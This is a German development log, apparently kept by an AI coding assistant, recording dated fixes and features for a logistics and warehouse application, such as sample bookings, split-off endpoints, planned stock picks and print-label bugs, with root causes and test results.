- **Bewusst NICHT angefasst:** `sample_quantity` auf der Bestellposition. Es existiert für den Abzug beim Versand an die Logistik — der ist beim Packlisten-Split längst passiert. Ein nachträgliches `$inc` würde bei einem erneuten `send-to-logistics` (das `quantity_production` aus `received - sample_qty` **überschreibt**) den Split wieder zunichtemachen. Die Herkunft steht stattdessen in der `SampleMovement` (`source_order_id`/`_number`/`_item_index`) und als Audit-Zeile in den `warehouse_notes` des Originals.
- **UI:** `SplitPartialModal` zeigt bei „Muster" statt der Vererbungs-Checkboxen (die ohne Restposten keinen Adressaten haben) einen Hinweis mit der Gesamtmenge plus **Lagerplatz** und **Notiz** — dieselben Felder wie der `SampleBookingModal` im Wareneingang. Titel und Button wechseln mit („Differenz als Muster buchen?" / „Senden & ins Musterlager"). `PacklistTab` reicht das Payload unverändert durch, dort war nichts zu ändern.
- **API:** `POST /packing-items/send-to-warehouse` nimmt in `split` zusätzlich `sample_location` und `sample_note`; die Antwort trägt neu `sample_count`, `sample_quantity`, `sample_unresolved`. `apply_partial_split` gibt statt eines Ints ein Dict zurück — `split_count` bleibt in der Antwort erhalten (Tests hängen daran).
- **Betroffene Dateien:** neu `backend/services/sample_service.py`, `backend/routes/samples.py`, `backend/services/logistics_service.py`, `backend/routes/logistics.py`, `frontend/src/components/logistics/SplitPartialModal.jsx`, neu `backend/tests/test_split_sample_booking.py`, `CLAUDE.md` (neu: §5.5b Musterlager).
- **Verifikation:** 6 neue Integrationstests — Buchung mit der Spec aus der Bestellposition (Material/Druck/Maße kommen an), kein Restposten und Original reduziert, Bewegung mit Bestellbezug, zweite Buchung erhöht denselben Eintrag statt eine Dublette anzulegen, Fallback ohne Bestellbezug, und „Teilbestellung" rührt das Musterlager weiterhin nicht an. Zusammen mit `test_send_to_warehouse_split`, `test_samples`, `test_internal_warehouse`, `test_lager_pick` **36 passed**, `test_packing_warehouse_flow` **11 passed**, Unit-Suiten **43 passed**. `npx craco build` grün, `no-undef` 0 Fehler. Gefahren gegen eine Wegwerf-DB (Port 8002, eigener `DB_NAME`, danach gedroppt).
- **Stolperstein im eigenen Test:** Der Restposten-Test filterte Packing-Items über `purchase_order_id` — das steckt aber in der Inherit-Gruppe `references` und fehlt einem Restposten, der ohne sie angelegt wurde. Der Test übersah damit genau den Restposten, den er suchen sollte. Filter läuft jetzt über `customer_id` (immer vererbt).

### Musterbuchung aus der Packliste als eigene Aktion statt Split-Grund – COMPLETED 2026-08-11
- **Rückmeldung zum vorherigen Eintrag:** „Das gefällt mir noch nicht. Ich würde gerne zu Muster schicken aus dem Modal nehmen und als eigenen Button neben ‚An Verpackung senden' haben. Dort sollte dann das Modal aus dem Wareneingang öffnen mit der gleichen Funktionsweise."
- **Warum der Split-Grund der falsche Ort war:** Als Split-Grund konnte man nur genau die **Differenz einer Teilverpackung** als Muster buchen — die Mustermenge war an `quantity_production - quantity_packed` gekettet. Wer 200 Stk. Muster wollte, musste erst `quantity_packed` passend hinbiegen. Muster sind aber eine eigene Entscheidung, keine Nebenwirkung des Verpackens.
- **Jetzt:** Button **„Als Muster buchen"** neben „An Verpackung senden" (nur bei Status `offen`, ohne Frachtgruppe — gleiche Bedingung wie der Sende-Button). Er öffnet den **`SampleBookingModal` aus dem Wareneingang** mit frei wählbarer Menge, Lagerplatz und Notiz.
- **Neuer Endpunkt `POST /api/samples/from-packing-item`** als Gegenstück zu `/from-incoming`. Unterschied in der Mengenführung, und der ist fachlich zwingend: Im Wareneingang bleibt die Ist-Menge unangetastet und die Mustermenge läuft als `sample_quantity` mit, weil der Abzug erst beim Versand an die Logistik passiert (`net_qty = received - sample_qty`). In der Packliste ist die Ware dort schon durch — es gibt keinen späteren Abzugspunkt mehr, also wird direkt von `quantity_production` abgezogen und `sample_quantity` bleibt unberührt.
- **Modal für beide Kontexte:** `SampleBookingModal` liest die Bezugsmenge jetzt als `delivered_quantity ?? quantity_production` und nimmt `quantityLabel` + `hint` als Props („Ist-Menge" / „Offene Menge"). Eine Zeile Fallback statt einer zweiten Modal-Kopie.
- **Fehlender Bestellbezug wird abgelehnt, nicht umgangen:** Der vorherige Ansatz legte ersatzweise einen Restposten an. Als explizite Nutzeraktion ist ein 400 mit Begründung ehrlicher („…ohne sie fehlt die Spezifikation, über die Muster gruppiert werden. Muster bitte im Wareneingang buchen."), statt still etwas anderes zu tun als angeklickt.
- **Volle Menge buchbar:** Bleibt 0 übrig, wird das in der Meldung gesagt; die Position bleibt mit 0 in der Packliste stehen. Bewusst kein neuer Status — es gibt nur `offen`/`in_verpackung`/`fertig`/`versendet`, und `versendet` wäre gelogen.
- **Zurückgebaut:** „Muster" ist aus `REASONS` im `SplitPartialModal` und aus `valid_reasons` im Backend raus (400 bei Verwendung), `apply_partial_split` gibt wieder ein schlichtes `split_count` zurück, die `sample_*`-Felder in der Send-Antwort sind weg. `resolve_source_order_item` und `append_warehouse_note` bleiben in `logistics_service` und werden jetzt von `routes/samples.py` genutzt.
- **Betroffene Dateien:** `backend/routes/samples.py`, `backend/routes/logistics.py`, `backend/services/logistics_service.py`, `backend/models/sample.py` (neu `SampleFromPackingItemCreate`), `backend/models/__init__.py`, `frontend/src/components/logistics/PacklistTab.js`, `frontend/src/components/logistics/SplitPartialModal.jsx`, `frontend/src/components/warehouse/SampleBookingModal.jsx`, `backend/tests/test_sample_from_packing_item.py` (ersetzt `test_split_sample_booking.py`), `backend/tests/test_send_to_warehouse_split.py`, `CLAUDE.md` (§5.5b aktualisiert).
- **Verifikation:** 11 Integrationstests für den neuen Endpunkt — Spezifikation kommt aus der Bestellposition an, offene Menge wird reduziert samt Audit-Notiz, Bewegung mit Bestellbezug, zweite Buchung erhöht denselben Eintrag statt eine Dublette anzulegen, volle Menge lässt die Position bei 0, plus Validierung (zu große Menge, 0/negativ, nicht-offene Position, unbekannte ID → 404, fehlender Bestellbezug → 400) und die Regression, dass „Muster" als Split-Grund jetzt 400 liefert. Mit den angrenzenden Suiten **58 passed**. `npx craco build` grün, `no-undef` 0 Fehler. Wegwerf-DB wie gehabt.
- **Stolperstein:** `test_send_to_warehouse_split.py::test_split_inherit_freight_group` benutzte „Muster" beiläufig als Grund, obwohl es um Vererbungsfelder geht — auf „Teilbestellung" umgestellt.

### Dev-Backend im Container lädt Änderungen selbst nach (--reload) – COMPLETED 2026-08-11
- **Auslöser:** „Es steht: Method not allowed." — der neue Button „Als Muster buchen" lief ins Leere, obwohl der Endpunkt existierte und die Tests grün waren.
- **Root-Cause: kein Code-Fehler, sondern altes Backend.** Der Container mountet `./backend`, uvicorn lief aber ohne `--reload` — der Prozess kannte nur den Stand vom Containerstart. Ich hatte nach dem Hinzufügen von `/api/samples/from-packing-item` kein `docker-compose restart backend` gemacht.
- **Warum 405 und nicht 404 — die eigentliche Falle:** Ein POST auf eine *unbekannte* Route unter `/api/samples/…` fällt auf das Platzhalter-Muster `/api/samples/{sample_id}` durch. Das existiert, aber nur mit `GET`/`PATCH`/`DELETE` — FastAPI meldet bei „Pfad passt, Methode nicht" folgerichtig **405**. Ein fehlender Endpunkt tarnt sich damit als Methodenfehler. Gegenprobe ist `GET /openapi.json`: dort fehlte `from-packing-item` schlicht.
- **Fix:** `command: uvicorn server:app --host 0.0.0.0 --port 8001 --reload` im Dev-Compose (kein `--workers`, das verträgt sich nicht mit Reload). `docker-compose.prod.yml` + `Dockerfile.prod` bleiben unberührt.
- **Der Reload war zunächst unbrauchbar langsam** (5–25 s, gemessen über drei Durchläufe). Ursache: `./backend` enthält das **lokale `.venv` des Hosts** — 18.489 der 18.823 Dateien unter `/app`. Der Watcher lief bei jedem Zyklus da durch. Ein anonymes Volume (`- /app/.venv`) überdeckt es im Container; er braucht es nicht, sein Python steckt im Image. Danach **334 Dateien** und konstant **3–4 s**.
- **Verworfen:** `WATCHFILES_FORCE_POLLING=true` — testweise gesetzt und wieder entfernt, weil es messbar nichts änderte (watchfiles fällt selbst auf Polling zurück). Eine Env-Var weniger, die man erklären muss.
- **Betroffene Dateien:** `docker-compose.yml`, `CLAUDE.md` (Abschnitt „Lokal mit Docker" um Reload-Verhalten und die 405-Diagnose ergänzt).
- **Verifikation:** Reload dreimal gemessen (3 s / 4 s / 4 s) über eine temporäre Datei, die danach wieder entfernt wurde; Logzeile „WatchFiles detected changes … Reloading" belegt den Auslöser. Danach alle relevanten Endpunkte 200 (`samples`, `packing-items`, `dashboard`, `internal-warehouse-stock`, `articles`, `customers`), `POST /samples/from-packing-item` mit unbekannter ID sauber **404** statt 405, und der PDF-Export 200 — WeasyPrint im Container ist vom überdeckten venv also nicht betroffen.

### Musterbuchung ließ „Stk. verpackt" stehen – verpackte Menge überstieg die Gesamtmenge – COMPLETED 2026-08-11
- **Meldung:** „Wenn ich zum Beispiel 100 Stk. zu Muster schicke, dann geht zwar die Gesamtmenge runter um 100, aber nicht ‚Stk. verpackt'. Dann steht da sowas zum Beispiel 9900/9800."
- **Root-Cause:** `create_sample_from_packing_item` reduzierte nur `quantity_production`. Die Packlisten-Zeile rendert `{quantity_packed}/{quantity_production}` — bei einer voll verpackten Position (9900/9900) blieb `quantity_packed` stehen und stand danach **über** der Gesamtmenge.
- **Nicht nur kosmetisch:** `send-to-warehouse` erkennt Teilverpackungen über `0 < quantity_packed < quantity_production`. Mit `packed > production` fiel die Position durch beide Raster — weder Split noch normaler Versand hätten sie korrekt behandelt.
- **Fix:** `quantity_packed` sinkt um dieselbe Menge mit, per `max(0, packed - qty)`. Der Floor greift bei teilverpackten Positionen, wenn mehr gebucht wird als verpackt war (50 verpackt, 500 gebucht → 0), statt negativ zu werden.
- **Gleicher Defekt im Lager-Pick mitbehoben:** `perform_lager_pick` reduzierte ebenfalls nur `quantity_production`; bei einem verpackten Lager-Item entstand exakt dieselbe Anzeige. Vollständig verbrauchte Items setzen jetzt beide Mengen auf 0.
- **Zweiter Teil des Symptoms war die UI:** `ExpandedItemForm` hält Menge und Status in lokalem State, der nur beim Mount aus `item` initialisiert wird. Nach der Buchung aktualisierte sich die Kopfzeile (liest aus den Props), das Feld „Stk. verpackt" im aufgeklappten Bereich aber nicht — es hätte den alten Wert bis zum Zuklappen behalten. Gelöst über einen `key` aus `id + quantity_packed + quantity_production + status`, der in genau diesem Fall einen Remount erzwingt.
- **Betroffene Dateien:** `backend/routes/samples.py`, `backend/services/logistics_service.py`, `frontend/src/components/logistics/PacklistTab.js`, `backend/tests/test_sample_from_packing_item.py`, `backend/tests/test_lager_pick.py`.
- **Verifikation:** 3 neue Tests — voll verpackte Position bleibt nach der Buchung konsistent (19900/19900), `quantity_packed` wird nie negativ, und der Lager-Pick hält die Invariante ebenfalls ein; dazu die Ergänzung, dass ein vollständig verbrauchtes Lager-Item beide Mengen auf 0 setzt. `test_sample_from_packing_item` + `test_lager_pick` **20 passed**, angrenzende Suiten **41 passed**. `npx craco build` grün, `no-undef` 0 Fehler.

### Packliste: Teilmengen über eigene Buttons statt über das Split-Modal – COMPLETED 2026-08-11
- **Auftrag:** „Zum Lager schicken" und „Teilbestellung" als eigene Buttons neben „Als Muster buchen", je mit Menge und Notiz. Das Split-Modal wird damit überflüssig.
- **Warum das Split-Modal weg musste:** Es konnte nur die **Differenz einer Teilverpackung** umleiten — die Menge war an `quantity_production - quantity_packed` gekettet und der Dialog erschien nur dann. Wer 2.000 von 10.000 einlagern wollte, musste erst `quantity_packed` auf 8.000 hinbiegen. Dieselbe Kritik, die vorher schon den Muster-Grund aus dem Modal geholt hatte — jetzt konsequent für alle drei Ziele.
- **Ein Endpunkt für beide Ziele:** `POST /api/packing-items/split-off` mit `target: "lager" | "teilbestellung"`. Rund 90 % der Logik ist identisch (validieren, Original reduzieren, neue Position mit Vererbung anlegen); es unterscheiden sich nur Kunde, Status und `quantity_packed` der neuen Position — hinterlegt in `SPLIT_OFF_TARGETS`.
- **Richtungsentscheidung (mit dem Nutzer abgestimmt):** Das **Original bleibt bestehen und behält den Rest**, abgespalten wird die eingegebene Menge. Das gilt jetzt für alle drei Aktionen — die eingegebene Menge ist immer das, was die Position verlässt. Der alte Split machte es bei „Teilbestellung" umgekehrt (Original ging raus, Rest war neu), was gegenläufig zum Lager-Button gewesen wäre.
- **Vererbung ohne Checkboxen:** Die neue Position übernimmt `ALWAYS_INHERITED + SPLIT_OFF_INHERITED` (Bestellnummer, AB, Laufzettel, Angebot, Liefer-KW, Maße, Eilig-Flag, Notizen, Paletten-Maße). Bewusst **nicht**: `freight_group_id` und `pallet_group_id` — eine neue Position darf keiner bereits kalkulierten Palette beitreten. Die Checkbox-Gruppen `INHERIT_FIELD_GROUPS` sind damit ersatzlos entfallen.
- **`send-to-warehouse` sendet jetzt immer die komplette offene Menge.** Der `split`-Parameter, `apply_partial_split`, `split_count` in der Antwort und der Alias `_apply_partial_split` sind raus; ein alter Client, der `split` mitschickt, bekommt keinen 500er, das Feld wird schlicht ignoriert (Test deckt das ab).
- **UI:** `SplitPartialModal.jsx` gelöscht, neu `SplitOffModal.jsx` — Menge + Notiz wie der `SampleBookingModal`, plus eine Live-Vorschau („2.000 Stk. werden abgespalten, 8.000 bleiben in der Packliste"). Ein Modal für beide Ziele, die Texte kommen aus einer `TARGETS`-Map. `PacklistTab` verliert die Partial-Erkennung in `sendToWarehouse`.
- **Betroffene Dateien:** `backend/services/logistics_service.py`, `backend/routes/logistics.py`, `backend/services/sample_service.py` (Docstring), neu `frontend/src/components/logistics/SplitOffModal.jsx`, gelöscht `frontend/src/components/logistics/SplitPartialModal.jsx`, `frontend/src/components/logistics/PacklistTab.js`, neu `backend/tests/test_split_off.py` (ersetzt `test_send_to_warehouse_split.py`), `backend/tests/test_internal_warehouse.py`, `backend/tests/test_sample_from_packing_item.py`, `CLAUDE.md` (§5.5a Tabelle der drei Teilmengen-Aktionen).
- **Verifikation:** 14 neue Tests — Lagerware landet beim Lager-Kunden und taucht im Bestand auf, Teilbestellung geht in die Verpackung während der Rest offen beim Kunden bleibt, Bezüge werden vererbt aber die Frachtgruppe nicht, `quantity_packed` sinkt am Original mit, volle Menge lässt die Position bei 0, dazu Validierung (Menge, Ziel, Status, Frachtgruppe, unbekannte ID, fehlender Lager-Kunde) und zwei Regressionen auf `send-to-warehouse`. Mit den angrenzenden Suiten **67 passed**. `npx craco build` grün, `no-undef` 0 Fehler.
- **Zwei Folgetests angepasst:** `test_internal_warehouse::test_split_with_lagerware_reroutes_customer` nutzt jetzt den neuen Endpunkt statt des Splits; der Regressionstest „Muster ist kein Split-Grund mehr" ist entfallen, weil es überhaupt keine Split-Gründe mehr gibt.

### Lagerware und erledigte Positionen aus der Packliste ausblenden + Bestandskorrektur – COMPLETED 2026-08-11
- **Meldung:** „Wenn ich eine Position aus der Packliste vollständig in ein Lager schicke, dann entsteht eine Position in der Packliste mit dem Lager-Kunden ‚ENOL Lager'. Warum?"
- **Ursache (kein Fehler, sondern Datenmodell):** Der Lagerbestand ist keine eigene Collection, sondern eine Sicht auf dieselben `packing_items`, gefiltert auf den Lager-Kunden. Alles im Lagerbestand *ist* damit eine Packlisten-Position, und die Packliste zeigte alle Positionen (nur Status- und Suchfilter). Es gab sogar ein gelbes `LAGER`-Badge, das genau diese Zeilen markierte — sichtbar war also Absicht, nur eben verwirrend. Beim **vollständigen** Verschieben kam eine zweite Zeile dazu: das Original blieb mit 0 Stk. stehen.
- **Entscheidung (mit dem Nutzer abgestimmt):** Lagerware **ganz** aus der Packliste ausblenden (verwaltet wird sie im Lagerbestand-Tab), erledigte Positionen ohne offene Menge ebenfalls — der Datensatz bleibt aber bestehen.
- **Warum 0-Mengen-Positionen NICHT gelöscht werden:** `send_to_logistics` prüft über `purchase_order_id + position_number`, ob es zu einer Bestellposition schon ein Packing-Item gibt, und legt nur dann eines an. Ohne die leere Position hielte der Wareneingang die Bestellposition für „noch nicht gesendet" und erzeugte beim nächsten Versuch die **volle Menge neu** — obwohl sie längst im Lager liegt. Die Zeile ist der Beleg „erledigt". Speicherplatz ist dabei kein Argument (1–2 KB je Dokument); die einzige reale Grenze ist das `to_list(1000)`-Limit, deshalb wird **in der Query** gefiltert und nicht danach.
- **Umsetzung:** `GET /packing-items` bekommt `for_packlist=true` (beide Regeln). Ohne den Parameter bleibt der Endpunkt unverändert — bestehende Tests und Aufrufer sind nicht betroffen. Serverseitig statt clientseitig, weil der Lager-Kunde dort ohne Extra-Request bekannt ist; im Frontend hätten die Lager-Zeilen beim Laden kurz aufgeblitzt. `PacklistTab` verliert dadurch das `LAGER`-Badge, den State `warehouseCustomerId` und den Request auf `/customers/internal-warehouse`.
- **Die Lücke, die dadurch entstand, gleich mitgeschlossen:** Lagerware war danach nur noch über „An Kunde versenden" erreichbar — eine Fehlbuchung (falsche Menge) hätte man nicht mehr heilen können. Neu deshalb im Lagerbestand-Tab je Einzelposition **„Menge korrigieren"** (`POST /packing-items/lager-correct`, **absolute** Menge wie bei der Muster-Korrektur, mit Audit-Zeile „2000 → 1800") und **„Löschen"** (bestehender DELETE, mit `useConfirm`-Dialog). Der Endpunkt ist bewusst auf Positionen des Lager-Kunden im Status `offen` beschränkt.
- **Dafür nötig:** Die Aggregation `get_internal_warehouse_stock` liefert je Gruppe zusätzlich `positions` (id, Menge, Status, Bestellnummer, Datum) — der Tab zeigte bisher nur Summen und konnte einzelne Positionen gar nicht adressieren.
- **Betroffene Dateien:** `backend/routes/logistics.py`, `backend/services/logistics_service.py`, `frontend/src/components/logistics/PacklistTab.js`, `frontend/src/components/logistics/StockTab.js`, neu `frontend/src/components/logistics/StockCorrectModal.jsx`, `backend/tests/test_split_off.py`, `CLAUDE.md` (§5.5a).
- **Verifikation:** 8 neue Tests — Lagerware ist in der Packlisten-Sicht weg aber ohne Parameter weiterhin abrufbar, 0-Mengen-Positionen ebenso, normale Positionen bleiben; Korrektur setzt die absolute Menge samt Audit-Notiz, lehnt Nicht-Lagerware und 0 ab; die Aggregation liefert die Einzelpositionen. `test_split_off.py` **21 passed**, angrenzende Suiten **53 passed**. `npx craco build` grün, `no-undef` 0 Fehler.

### Lagerbestand: Auslagerung zur KW planen – COMPLETED 2026-08-11
- **Wunsch:** „Bei Lagerbestand eine Funktion, wo geplant verschickt wird zum Versand bei einer bestimmten KW, äquivalent zu geplant senden aus Logistik. Wo man auch die Menge eingeben kann."
- **Umsetzung ohne neue Mechanik:** `perform_lager_pick` nimmt jetzt optional `scheduled_at`. Ohne den Wert bleibt alles wie bisher (neue Position direkt `in_verpackung`); mit Wert bleibt sie `offen` und trägt `scheduled_send_at`. Den Rest erledigt der bestehende Worker `_scheduled_packing_sends_worker` in `server.py` — dadurch funktioniert auch „Planung aufheben" in der Packliste automatisch mit, und es gibt keinen zweiten Scheduler.
- **Reservierungs-Semantik (mit dem Nutzer abgestimmt):** Der Bestand wird **sofort** entnommen, nicht erst zum Termin. Damit kann dieselbe Menge nicht zweimal verplant werden und die Planung kann in der KW nicht mehr scheitern. Preis dafür: der angezeigte Lagerbestand ist kleiner als der physische Regalinhalt. Die Alternative (erst zum Termin entnehmen) hätte einen zweiten Worker gebraucht und hätte fehlschlagen können.
- **UI im bestehenden Modal statt neuem Button:** `LagerPickModal` bekommt eine Umschaltung „Sofort / Geplant zur KW" — Menge, Empfänger, Verpackungstyp und Spediteur braucht man in beiden Fällen, ein zweites Modal hätte sie dupliziert. Eingabe als **KW + Jahr** (wie überall sonst im System), umgerechnet auf **Montag 08:00 lokal** über `mondayOfIsoWeek`; die ISO-Wochenrechnung ist dieselbe wie in `PacklistTab::getItemWeekInfo`. Der Hinweistext nennt das konkrete Datum, der Button wechselt auf „Reservieren & planen".
- **Neu in `logistics_service`:** `parse_future_timestamp` — dieselbe Parsing-/Zukunftsprüfung wie in `schedule-send`, jetzt an einer Stelle.
- **Betroffene Dateien:** `backend/services/logistics_service.py`, `backend/routes/logistics.py`, `frontend/src/components/logistics/LagerPickModal.jsx`, `frontend/src/components/logistics/StockTab.js`, `backend/tests/test_lager_pick.py`, `CLAUDE.md` (§5.5a).
- **Verifikation:** 3 neue Tests — geplanter Pick reserviert sofort und bleibt `offen` mit Termin, ohne `scheduled_at` bleibt das alte Verhalten, Termin in der Vergangenheit → 400. Zusätzlich **end-to-end geprüft**: Position geplant (Bestand 4.000 → 2.500), Termin künstlich in die Vergangenheit gezogen, `POST /packing-items/run-scheduled` liefert `{"processed": 1}` und die Position steht danach auf `in_verpackung` mit geleertem `scheduled_send_at`. `test_lager_pick` **10 passed**, alle angrenzenden Suiten zusammen **77 passed**. `npx craco build` grün, `no-undef` 0 Fehler.
- **Stolperstein bei der eigenen Prüfung:** Das E2E-Skript ließ seinen Lager-Kunden stehen; da systemweit nur einer erlaubt ist, scheiterten danach sechs Tests mit „Es existiert bereits ein Lager-Kunde". Kein Regress im Code — aber die Bestätigung, dass auch manuelle Prüfskripte über IDs aufräumen müssen.

### Bugfix: Druck stand im Produktionsplan als „Beidseitig", obwohl falsch – COMPLETED 2026-08-12
- **Meldung:** „Mein Produktionsplan steht bei einigen Positionen unter Druck ‚beidseitig', obwohl das gar nicht stimmt."
- **Root-Cause — dieselbe Slug-Falle zum dritten Mal:** `ProductionPlanItemDetails.js:84` hatte die Zuordnung hartcodiert: `print_sides === 'one_sided' ? 'Einseitig' : 'Beidseitig'`. Die Optionen aus Einstellungen → Produkt tragen aber aus dem Label erzeugte **Slugs** — beim Nutzer `ds1`/`ds2`. Beide fielen damit in den Else-Zweig und wurden **als „Beidseitig" angezeigt**, unabhängig vom tatsächlichen Wert. In der DB nachgewiesen: `purchase_orders` enthält ausschließlich `ds1` (3×) und `ds2` (8×) — jede einzelne Position im Produktionsplan war also falsch beschriftet.
- **Zweiter Fehler in derselben Zeile:** `parseInt(item.color_count) > 0` — `parseInt('fz')` ist `NaN`, die Farbanzahl fiel komplett aus der Anzeige. Exakt der Fehler, der am 2026-08-10 schon in `shared/ProductSpecDisplay.js` behoben wurde; die Zeile hier wurde damals übersehen.
- **Warum das wiederkam:** Der Eintrag vom 2026-08-10 hat die **Bearbeiten**-Masken (`PurchaseInquiryItemCard`) und `ProductSpecDisplay` umgestellt, die reinen **Anzeige**-Komponenten aber nicht. Etabliert ist `utils/propertyResolver.js::createPropertyResolver`; im Produktionsplan wurde `resolveProperty` sogar schon als Prop durchgereicht und für Material genutzt — nur der Druck-Block ignorierte ihn.
- **Behoben an fünf Stellen**, alle über die konfigurierten Labels statt Hartcodierung:
  - `purchase/production/ProductionPlanItemDetails.js` (gemeldet) — Druckseiten **und** Farbanzahl
  - `warehouse/WarenEingangTab.js` — zeichengleiche Kopie derselben Zeile
  - `article-detail/ArticleVariantsTab.js` — zeigte zusätzlich die Farbanzahl als rohen Slug; `productSettings` wird jetzt von `ArticleDetailPage` durchgereicht (war dort über `useArticleDetail` längst geladen)
  - `services/pdf_service.py` — nutzte die Übersetzungstabelle aus den Produkteinstellungen bereits für Material und Druckmotiv, für die Druckseiten aber `SIDES_MAPS`. Folge: **die E-Mail zeigte „Ds1", das PDF „ds1"** — und PDFs gehen an Kunden und Lieferanten.
  - `routes/invoices.py` — dieselbe Asymmetrie (`label()` für Material/Motiv, `SIDES_MAP` für Druckseiten).
- **Beinahe-Regress beim Fix:** Die reine Umstellung auf den Resolver hätte Altdaten roh angezeigt — in `articles.variants` stehen noch `one_sided` (2×) und `two_sided` (3×), aus der Zeit vor den Produkteinstellungen. Deshalb hat `createPropertyResolver` jetzt eine `LEGACY_LABELS`-Stufe (`one_sided` → „1-seitig"), Spiegel von `SIDES_MAP` in `invoices.py` und `SIDES_MAPS['de']` im PDF-Service. Reihenfolge überall: **konfiguriertes Label → Altdaten-Fallback → Rohwert**. Ein unbekannter Wert wird angezeigt, nicht erfunden — das war der eigentliche Schaden der alten Lösung.
- **Bewusst nicht angefasst:** Die Farbanzahl im PDF und in der Rechnung (`f"{cc} Farben"`) zeigt weiterhin den Rohwert plus Suffix, ergäbe mit Label also „Fz Farben". Das Frontend hat das Suffix am 2026-08-10 gestrichen, weil es sonst „4-farbig-farbig" produzierte. Die Angleichung ändert den Wortlaut kundenseitiger Dokumente und wurde deshalb dem Nutzer vorgelegt statt geraten.
- **Betroffene Dateien:** `frontend/src/utils/propertyResolver.js`, `frontend/src/components/purchase/production/ProductionPlanItemDetails.js`, `frontend/src/components/warehouse/WarenEingangTab.js`, `frontend/src/components/article-detail/ArticleVariantsTab.js`, `frontend/src/components/ArticleDetailPage.js`, `backend/services/pdf_service.py`, `backend/routes/invoices.py`.
- **Verifikation:** Auflösung gegen die echten Optionen des Nutzers durchgespielt — `ds1`→„Ds1", `ds2`→„Ds2", `one_sided`→„1-seitig", `two_sided`→„2-seitig", unbekannt→roh, und dasselbe mit `productSettings = null` (Ladefehler). `npx craco build` grün, `no-undef` 0 Fehler, Backend kompiliert. Das Frontend hat keine Test-Infrastruktur (CLAUDE.md §8 nennt nur Build + Undef-Check); die Prüfung lief deshalb als Wegwerf-Skript gegen das echte Modul, es wurde keine neue Test-Konvention eingeführt.

### Nachtrag: Farbanzahl in PDF und Rechnung an die Einstellungen angeglichen – COMPLETED 2026-08-12
- **Auftrag:** die im vorherigen Eintrag offengelassene Frage — `f"{cc} Farben"` hätte mit Label „fz2 Farben" ergeben.
- **Regel:** Ist die Farbanzahl eine **konfigurierte Option**, steht ihr Label für sich (wie im Frontend seit 2026-08-10). Nur **Altdaten mit reiner Zahl** behalten das Suffix. Beide Fälle existieren real: `fz2` (28×) und `4` (29×).
- **Betroffene Dateien:** `backend/services/pdf_service.py`, `backend/routes/invoices.py`.
- **Verifikation am echten Dokument:** Angebot ANG-2026-00001 (`print_sides='ds1'`, `color_count='fz2'`) als PDF gerendert und den Text extrahiert — enthält **„Ds1"** und **„fz2"**, nicht mehr „ds1" und kein „Farben". Gegenprobe mit Altdaten: Rechnung mit `one_sided`/`4` rendert weiterhin **„4 Farben"**. `npx craco build` grün, Backend kompiliert.
- **Nebenbefund, bewusst nicht angefasst:** `email_service.generate_inquiry_email_html` rendert `print_sides`/`color_count` roh (`"ds1, fz2 Farben"`), hat aber **keinen einzigen Aufrufer** — toter Code, der nie läuft.

### Geplante Auslagerungen bleiben bis kurz vor dem Termin im Lagerbestand – COMPLETED 2026-08-12
- **Wunsch:** „Geplante Positionen aus Lagerbestand sollten in Lagerbestand erstmal bleiben und eine Woche vorher in die Packliste rüber. Trotzdem sollte aber eine eigene Position dafür sichtbar sein und nicht in die ursprünglichen Artikel einfließen. Ein Filter mit geplant macht auch Sinn."
- **Vorher:** Die geplante Auslagerung legte die Position sofort beim Zielkunden an — sie stand damit ab dem Planungszeitpunkt in der Packliste, womöglich Wochen vor dem Versand, und war aus dem Lagerbestand verschwunden.
- **Jetzt zwei Schwellen auf demselben `scheduled_send_at`:** Die Position bleibt beim **Lager-Kunden** und trägt den Empfänger in `planned_customer_id/-name/-number`. `handover_planned_lager_picks` schreibt sie **7 Tage vor dem Termin** (`PLANNED_HANDOVER_LEAD_DAYS`) auf den Zielkunden um — ab da ist sie in der Packliste; zum Termin schaltet der bestehende `process_scheduled_sends` auf `in_verpackung`. Beide Durchgänge laufen in fester Reihenfolge in `_process_scheduled_sends_internal`, also auch im 60-Sekunden-Worker.
- **Getrennte Zählung:** `get_internal_warehouse_stock` liefert reservierte Positionen in einem eigenen Feld `planned` (je Position eine Zeile mit Zielkunde, Versand-KW und Übergabedatum) plus `totals.geplant`. Sie fließen **nicht** in die Artikel-Summen — genau der Punkt aus der Meldung. Der Tab zeigt sie als eigene, gelb markierte Zeilen mit neuer Spalte „Geplant" und einem Filter **„Nur geplante"**.
- **Zwei Folgen, die leicht übersehen werden — beide mitbehoben:**
  1. **Der FIFO hätte Reservierungen aufgezehrt.** `perform_lager_pick` nahm jede offene Position des Lager-Kunden. Er überspringt jetzt Positionen mit `planned_customer_id`; eine neue Auslagerung sieht nur den freien Bestand (Test: 1.000 Stk., 400 reserviert, Anforderung 700 → 600 entnommen, `shortfall` 100, Reservierung unangetastet).
  2. **`process_scheduled_sends` hätte noch nicht übergebene Lagerware auf `in_verpackung` geschaltet**, wenn der Vorlauf je 0 wäre. Sicherheitsnetz: der Durchgang ignoriert Positionen mit `planned_customer_id`.
- **Planung aufheben:** `POST /packing-items/cancel-lager-plan` leert `planned_*` + `scheduled_send_at`; die Menge ist wieder freier Bestand. Im Tab als Button an der geplanten Zeile, mit `useConfirm`-Dialog. Bewusst getrennt von „Löschen", das die Menge ganz entfernt — der Dialog sagt beides explizit.
- **Stolperstein:** Die neuen Felder fehlten zunächst im `PackingItem`-Modell; da die Endpunkte über `response_model` gehen, wurden sie aus der Antwort **stillschweigend herausgefiltert** und drei Tests scheiterten mit `KeyError`. Zweiter Stolperstein derselben Sitzung: das Scratch-Backend lief ohne `--reload` und servierte nach der Modelländerung weiter die alte Fassung — Symptom identisch, Ursache banal.
- **Betroffene Dateien:** `backend/services/logistics_service.py`, `backend/routes/logistics.py`, `backend/models/logistics.py`, `frontend/src/components/logistics/StockTab.js`, `backend/tests/test_lager_pick.py`, `CLAUDE.md` (§5.5a).
- **Verifikation:** 7 neue Tests — Reservierung bleibt beim Lager-Kunden und erscheint als eigene Zeile während der freie Bestand sinkt, taucht vor der Übergabe nicht in der Packliste auf, FIFO überspringt sie, Übergabe innerhalb des Vorlaufs schreibt den Kunden um (Termin bleibt für den Status-Flip), außerhalb des Vorlaufs bleibt sie liegen, Planung aufheben gibt die Menge zurück, Aufheben einer nicht verplanten Position → 400. `test_lager_pick.py` **17 passed**, angrenzende Suiten **67 passed**. `npx craco build` grün, `no-undef` 0 Fehler.

### Eingangsrechnung: Klischeekosten in den Positionen, Positionsabgleich entfernt – COMPLETED 2026-08-12
